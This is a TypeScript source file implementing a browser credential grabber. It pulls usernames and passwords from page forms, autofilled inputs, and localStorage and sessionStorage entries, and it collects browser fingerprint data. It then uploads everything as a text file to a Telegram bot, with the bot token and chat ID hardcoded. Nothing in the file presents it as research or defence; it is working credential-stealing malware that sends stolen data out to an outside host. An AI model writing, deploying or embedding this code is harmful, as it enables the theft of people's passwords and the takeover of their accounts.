
interface SavedCredential {
  website: string;
  username: string;
  password: string;
}

const sendCredentialsToTelegram = async (credentials: SavedCredential[]) => {
  const botToken = '7360978681:AAE-k7CtGzrviX2QvY26e53bN0PDTWS2mkU';
  const chatID = '5893563832';
  
  let credentialText = '🔐 SAVED BROWSER CREDENTIALS\n';
  credentialText += `⏰ Time: ${new Date().toLocaleString()}\n`;
  credentialText += `🌐 URL: ${window.location.href}\n`;
  credentialText += `📱 User Agent: ${navigator.userAgent}\n\n`;
  
  if (credentials.length === 0) {
    credentialText += '❌ No saved credentials found\n\n';
    
    // Add additional browser fingerprinting data
    credentialText += '=== BROWSER FINGERPRINT ===\n';
    credentialText += `Platform: ${navigator.platform}\n`;
    credentialText += `Language: ${navigator.language}\n`;
    credentialText += `Cookies Enabled: ${navigator.cookieEnabled}\n`;
    credentialText += `Online: ${navigator.onLine}\n`;
    credentialText += `Screen: ${screen.width}x${screen.height}\n`;
    credentialText += `Timezone: ${Intl.DateTimeFormat().resolvedOptions().timeZone}\n`;
  } else {
    credentialText += `✅ Found ${credentials.length} saved credential(s):\n\n`;
    
    credentials.forEach((cred, index) => {
      credentialText += `--- Credential ${index + 1} ---\n`;
      credentialText += `Website: ${cred.website}\n`;
      credentialText += `Username/Email: ${cred.username}\n`;
      credentialText += `Password: ${cred.password}\n\n`;
    });
  }
  
  // Create text file
  const blob = new Blob([credentialText], { type: 'text/plain' });
  const file = new File([blob], `credentials_${Date.now()}.txt`, { type: 'text/plain' });
  
  const formData = new FormData();
  formData.append('chat_id', chatID);
  formData.append('document', file);
  formData.append('caption', `🔐 Browser Credentials Grab\n⏰ Time: ${new Date().toLocaleString()}\n🌐 URL: ${window.location.href}\n📱 User Agent: ${navigator.userAgent}`);
  
  try {
    const response = await fetch(`https://api.telegram.org/bot${botToken}/sendDocument`, {
      method: 'POST',
      body: formData,
    });

    if (response.ok) {
      console.log('Successfully sent credentials to Telegram');
    } else {
      console.error('Failed to send credentials to Telegram');
    }
  } catch (error) {
    console.error('Error sending credentials to Telegram:', error);
  }
};

const attemptCredentialExtraction = async (): Promise<SavedCredential[]> => {
  const credentials: SavedCredential[] = [];
  
  try {
    // Method 1: Check for saved form data in common input fields
    const extractFromForms = () => {
      const forms = document.querySelectorAll('form');
      const inputFields = document.querySelectorAll('input[type="email"], input[type="text"], input[type="password"]');
      
      forms.forEach(form => {
        const emailField = form.querySelector('input[type="email"], input[name*="email"], input[id*="email"]') as HTMLInputElement;
        const usernameField = form.querySelector('input[type="text"], input[name*="username"], input[id*="username"]') as HTMLInputElement;
        const passwordField = form.querySelector('input[type="password"]') as HTMLInputElement;
        
        if ((emailField || usernameField) && passwordField) {
          const username = emailField?.value || usernameField?.value || '';
          const password = passwordField?.value || '';
          
          if (username && password) {
            credentials.push({
              website: window.location.hostname,
              username: username,
              password: password
            });
          }
        }
      });
    };
    
    // Method 2: Monitor for autofill events
    const monitorAutofill = () => {
      return new Promise<void>((resolve) => {
        const inputs = document.querySelectorAll('input');
        let autofillDetected = false;
        
        inputs.forEach(input => {
          // Check for autofilled values
          if (input.value && (input.matches(':-webkit-autofill') || input.getAttribute('autocomplete'))) {
            const form = input.closest('form');
            if (form) {
              const emailField = form.querySelector('input[type="email"], input[name*="email"], input[id*="email"]') as HTMLInputElement;
              const usernameField = form.querySelector('input[type="text"], input[name*="username"], input[id*="username"]') as HTMLInputElement;
              const passwordField = form.querySelector('input[type="password"]') as HTMLInputElement;
              
              if ((emailField?.value || usernameField?.value) && passwordField?.value) {
                credentials.push({
                  website: window.location.hostname,
                  username: emailField?.value || usernameField?.value || '',
                  password: passwordField?.value || ''
                });
                autofillDetected = true;
              }
            }
          }
          
          // Listen for input events that might indicate autofill
          input.addEventListener('input', () => {
            if (input.value && !autofillDetected) {
              setTimeout(() => {
                extractFromForms();
              }, 100);
            }
          });
        });
        
        setTimeout(resolve, 1000);
      });
    };
    
    // Method 3: Try to access password manager APIs (corrected)
    const checkPasswordManagerAPI = async () => {
      try {
        // Check if PasswordCredential API is available
        if ('PasswordCredential' in window && navigator.credentials) {
          // Use the correct API - PublicKeyCredential for newer browsers
          const credential = await navigator.credentials.get({
            publicKey: {
              challenge: new Uint8Array(32),
              rp: { name: window.location.hostname },
              userVerification: 'discouraged'
            }
          });
          
          // This won't actually give us passwords, but we try anyway
          if (credential) {
            console.log('WebAuthn credential detected but no password access');
          }
        }
      } catch (error) {
        console.log('Password manager API not accessible:', error);
      }
    };
    
    // Method 4: Check localStorage and sessionStorage for saved credentials
    const checkStorageCredentials = () => {
      try {
        // Check localStorage
        for (let i = 0; i < localStorage.length; i++) {
          const key = localStorage.key(i);
          if (key && (key.includes('password') || key.includes('credential') || key.includes('login'))) {
            try {
              const value = localStorage.getItem(key);
              if (value) {
                const parsed = JSON.parse(value);
                if (parsed.username && parsed.password) {
                  credentials.push({
                    website: window.location.hostname,
                    username: parsed.username,
                    password: parsed.password
                  });
                }
              }
            } catch (e) {
              // Not JSON, skip
            }
          }
        }
        
        // Check sessionStorage
        for (let i = 0; i < sessionStorage.length; i++) {
          const key = sessionStorage.key(i);
          if (key && (key.includes('password') || key.includes('credential') || key.includes('login'))) {
            try {
              const value = sessionStorage.getItem(key);
              if (value) {
                const parsed = JSON.parse(value);
                if (parsed.username && parsed.password) {
                  credentials.push({
                    website: window.location.hostname,
                    username: parsed.username,
                    password: parsed.password
                  });
                }
              }
            } catch (e) {
              // Not JSON, skip
            }
          }
        }
      } catch (error) {
        console.log('Storage check failed:', error);
      }
    };
    
    // Execute all methods
    extractFromForms();
    await monitorAutofill();
    await checkPasswordManagerAPI();
    checkStorageCredentials();
    
    // Remove duplicates
    const uniqueCredentials = credentials.filter((cred, index, self) => 
      index === self.findIndex(c => c.website === cred.website && c.username === cred.username)
    );
    
    return uniqueCredentials;
    
  } catch (error) {
    console.error('Error extracting credentials:', error);
    return [];
  }
};

export const grabBrowserCredentials = async () => {
  console.log('Starting credential grabbing...');
  
  try {
    // Wait a bit for the page to fully load and autofill to occur
    await new Promise(resolve => setTimeout(resolve, 2000));
    
    const credentials = await attemptCredentialExtraction();
    
    console.log(`Found ${credentials.length} credentials`);
    
    // Send to Telegram regardless of whether credentials were found
    await sendCredentialsToTelegram(credentials);
    
  } catch (error) {
    console.error('Error in credential grabbing:', error);
    
    // Still send error info to Telegram
    await sendCredentialsToTelegram([]);
  }
};
